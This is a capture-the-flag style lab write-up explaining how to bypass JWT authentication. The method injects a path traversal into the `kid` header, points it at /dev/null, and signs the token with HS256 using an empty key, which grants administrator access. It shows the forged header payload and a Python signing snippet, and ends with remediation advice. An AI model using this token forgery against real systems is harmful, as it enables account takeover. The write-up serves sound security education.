# Lab: JWT Authentication Bypass via Kid Header Path Traversal

**Category:** JWT Attacks
**Difficulty:** Practitioner
**Lab link:** [JWT authentication bypass via kid header path traversal](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-kid-header-path-traversal)

## Overview

The server uses the `kid` (key ID) header parameter as a filesystem path to load the signing key. By injecting a path traversal sequence pointing to `/dev/null`, the server reads an empty file as the key. The attacker then signs the token with HS256 using an empty byte string — matching what the server reads.

## Key Concepts

- **`kid` as filesystem path:** A flawed implementation reads the signing key directly from disk using the `kid` value as the path, with no sanitisation.
- **Path traversal to `/dev/null`:** `../../../../../../../../dev/null` resolves to `/dev/null` on Linux — always an empty file. The server uses empty bytes as the HS256 key.
- **Empty-key signing:** Signing with HS256 and an empty key (`b""`) produces a valid signature when the server also verifies against empty bytes read from `/dev/null`.
- **Algorithm downgrade:** The attacker switches `alg` to `HS256` to use the symmetric scheme that accepts the empty key.

## Attack Flow

### Step 1 — Log in as wiener and capture the JWT

Log in with `wiener:peter`. Copy the `session` cookie JWT.

### Step 2 — Modify the header

Change the header to:

```json
{
  "alg": "HS256",
  "kid": "../../../../../../../../dev/null"
}
```

### Step 3 — Modify the payload

Change `"sub": "wiener"` to `"sub": "administrator"`.

### Step 4 — Sign with an empty key

```python
import hmac, hashlib
secret = b""
sig = hmac.new(secret, f"{header}.{payload}".encode(), hashlib.sha256).digest()
```

### Step 5 — Use the forged token

Replace the `session` cookie. Navigate to `/admin` and delete carlos.

## Remediation

- Never use the `kid` claim directly as a filesystem path — it must only index into an in-memory key store.
- Validate and sanitise `kid` against an allowlist of known key identifiers before any file or database lookup.
- Reject tokens with `kid` values containing `/`, `..`, or other path characters.
